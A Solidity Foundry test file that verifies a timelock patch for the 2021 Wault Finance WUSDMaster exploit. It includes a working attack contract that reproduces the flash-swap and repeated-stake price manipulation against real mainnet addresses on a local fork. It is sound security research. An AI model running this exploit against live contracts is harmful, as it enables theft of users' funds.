// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Wault Finance WUSDMaster exploit (BSC, Aug 2021).
//
// The fix (patch/fix.diff) is the mint/redeem timelock Wault shipped in
// WaultFinance/WUSD commit 91c541c: stake() records a WUSD claim that claimWusd()
// pays out from the next block (and an open claim blocks another stake), and
// redeem() burns the WUSD and records a claim that claimUsdt() pays out from the
// next block. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/WUSDMaster.sol) compiled with the on-chain contract's exact
// compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run: _shared/run_poc.sh 2021-08-WaultFinance_exp --match-path test/WaultFinance_patch.sol -vv

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPairP {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IRouterP {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IWUSDMasterP {
    function stake(uint256) external;
    function redeem(uint256) external;
    // patched contract only
    function claimWusd() external;
    function claimUsdt() external;
    function wusdClaimAmount(address) external view returns (uint256);
    function usdtClaimAmount(address) external view returns (uint256);
}

IERC20P constant WUSD = IERC20P(0x3fF997eAeA488A082fb7Efc8e6B9951990D0c3aB);
IERC20P constant BUSD = IERC20P(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56);
IERC20P constant USDT = IERC20P(0x55d398326f99059fF775485246999027B3197955);
IERC20P constant WEX = IERC20P(0xa9c41A46a6B3531d28d5c32F6633dd2fF05dFB90);
IPairP constant PAIR1 = IPairP(0x6102D8A7C963F78D46a35a6218B0DB4845d1612F); // WUSD/BUSD (WaultSwap)
IPairP constant PAIR2 = IPairP(0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE); // WBNB/USDT (Pancake)
IRouterP constant ROUTER = IRouterP(0xD48745E39BbED146eEC15b79cBF964884F9877c2); // WaultSwap router
IWUSDMasterP constant MASTER = IWUSDMasterP(0xa79Fe386B88FBee6e492EEb76Ec48517d1eC759a);

/// The DeFiHackLabs attack from test/WaultFinance_exp.sol (ContractTest.testExploit and
/// its two flash callbacks), moved into its own contract so it can run against both versions.
contract WaultAttacker {
    uint256 Pair1Amount;

    function run() external {
        Pair1Amount = WUSD.balanceOf(address(PAIR1)) - 1;
        PAIR1.swap(Pair1Amount, 0, address(this), new bytes(1));
        WUSD.approve(address(ROUTER), type(uint256).max);
        _swap(WUSD, BUSD, WUSD.balanceOf(address(this)));
    }

    function waultSwapCall(address, uint256, uint256, bytes calldata) external {
        WUSD.approve(address(MASTER), type(uint256).max);
        MASTER.redeem(WUSD.balanceOf(address(this)));
        PAIR2.swap(40_000_000 * 1e18, 0, address(this), new bytes(1));
        WUSD.transfer(address(PAIR1), Pair1Amount * 10_000 / 9975 + 1000);
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        USDT.approve(address(MASTER), type(uint256).max);
        USDT.approve(address(ROUTER), type(uint256).max);
        _swap(USDT, WEX, 23_000_000 * 1e18);
        for (uint256 i = 0; i < 68; i++) {
            MASTER.stake(250_000 * 1e18);
        }
        WEX.approve(address(ROUTER), type(uint256).max);
        _swap(WEX, USDT, WEX.balanceOf(address(this)));
        USDT.transfer(address(PAIR2), 40_121_000 * 1e18);
    }

    function _swap(IERC20P from, IERC20P to, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = address(from);
        path[1] = address(to);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}

contract WaultFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xa79fe386b88fbee6e492eeb76ec48517d1ec759a.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 9_728_755);
        vm.label(address(MASTER), "WUSDMaster");
        vm.label(address(WUSD), "WUSD");
        vm.label(address(WEX), "WEX");
        vm.label(address(USDT), "USDT");
        vm.label(address(BUSD), "BUSD");
    }

    function _applyPatch() internal {
        vm.etch(address(MASTER), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched WUSDMaster lets the attack net ~117,670 BUSD.
    function test_vulnerable_exploitProfits() public {
        uint256 wexBefore = WEX.balanceOf(address(MASTER));
        WaultAttacker attacker = new WaultAttacker();
        attacker.run();
        uint256 profit = BUSD.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker BUSD profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: WUSDMaster WEX before", wexBefore, 18);
        emit log_named_decimal_uint("vulnerable: WUSDMaster WEX after", WEX.balanceOf(address(MASTER)), 18);
        assertGt(profit, 100_000 ether, "vulnerable WUSDMaster should be exploited");
    }

    /// The patched WUSDMaster: the same attack reverts and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 wexBefore = WEX.balanceOf(address(MASTER));
        uint256 usdtBefore = USDT.balanceOf(address(MASTER));
        uint256 supplyBefore = WUSD.totalSupply();
        WaultAttacker attacker = new WaultAttacker();

        vm.expectRevert(bytes("you have to claim first"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker BUSD", BUSD.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: WUSDMaster WEX", WEX.balanceOf(address(MASTER)), 18);
        emit log_named_decimal_uint("patched: WUSDMaster USDT", USDT.balanceOf(address(MASTER)), 18);
        assertEq(BUSD.balanceOf(address(attacker)), 0, "attacker must not profit");
        assertEq(WEX.balanceOf(address(MASTER)), wexBefore, "WEX pile untouched");
        assertEq(USDT.balanceOf(address(MASTER)), usdtBefore, "USDT collateral untouched");
        assertEq(WUSD.totalSupply(), supplyBefore, "WUSD supply unchanged");
    }

    /// The patch keeps WUSD working: stake -> claim next block -> redeem -> claim next block.
    function test_patched_stakeAndRedeemWithOneBlockClaims() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 1_000 ether;
        deal(address(USDT), alice, amount);

        vm.startPrank(alice);
        USDT.approve(address(MASTER), type(uint256).max);
        WUSD.approve(address(MASTER), type(uint256).max);

        uint256 wexBefore = WEX.balanceOf(address(MASTER));
        MASTER.stake(amount);
        assertEq(USDT.balanceOf(alice), 0, "USDT taken");
        assertEq(WUSD.balanceOf(alice), 0, "no WUSD in the stake block");
        assertEq(MASTER.wusdClaimAmount(alice), amount, "claim recorded");
        assertGt(WEX.balanceOf(address(MASTER)), wexBefore, "10% bought WEX for the vault");

        vm.expectRevert(bytes("you have to claim first"));
        MASTER.stake(amount);
        vm.expectRevert(bytes("you cant claim yet"));
        MASTER.claimWusd();

        vm.roll(block.number + 1);
        MASTER.claimWusd();
        assertEq(WUSD.balanceOf(alice), amount, "WUSD minted 1:1 one block later");
        emit log_named_decimal_uint("patched: alice WUSD after claimWusd", WUSD.balanceOf(alice), 18);

        MASTER.redeem(amount);
        assertEq(WUSD.balanceOf(alice), 0, "WUSD burned");
        assertEq(MASTER.usdtClaimAmount(alice), amount, "redeem claim recorded");
        vm.expectRevert(bytes("you cant claim yet"));
        MASTER.claimUsdt();

        vm.roll(block.number + 1);
        uint256 expectedWex = WEX.balanceOf(address(MASTER)) * amount / (WUSD.totalSupply() + amount);
        MASTER.claimUsdt();
        vm.stopPrank();

        // wexPermille 100, treasuryPermille 7, feePermille 0 on chain: 89.3% back in USDT + pro-rata WEX
        assertEq(USDT.balanceOf(alice), amount * 893 / 1000, "USDT share paid");
        assertEq(WEX.balanceOf(alice), expectedWex, "pro-rata WEX paid");
        assertGt(expectedWex, 0);
        emit log_named_decimal_uint("patched: alice USDT after claimUsdt", USDT.balanceOf(alice), 18);
        emit log_named_decimal_uint("patched: alice WEX after claimUsdt", WEX.balanceOf(alice), 18);
    }
}
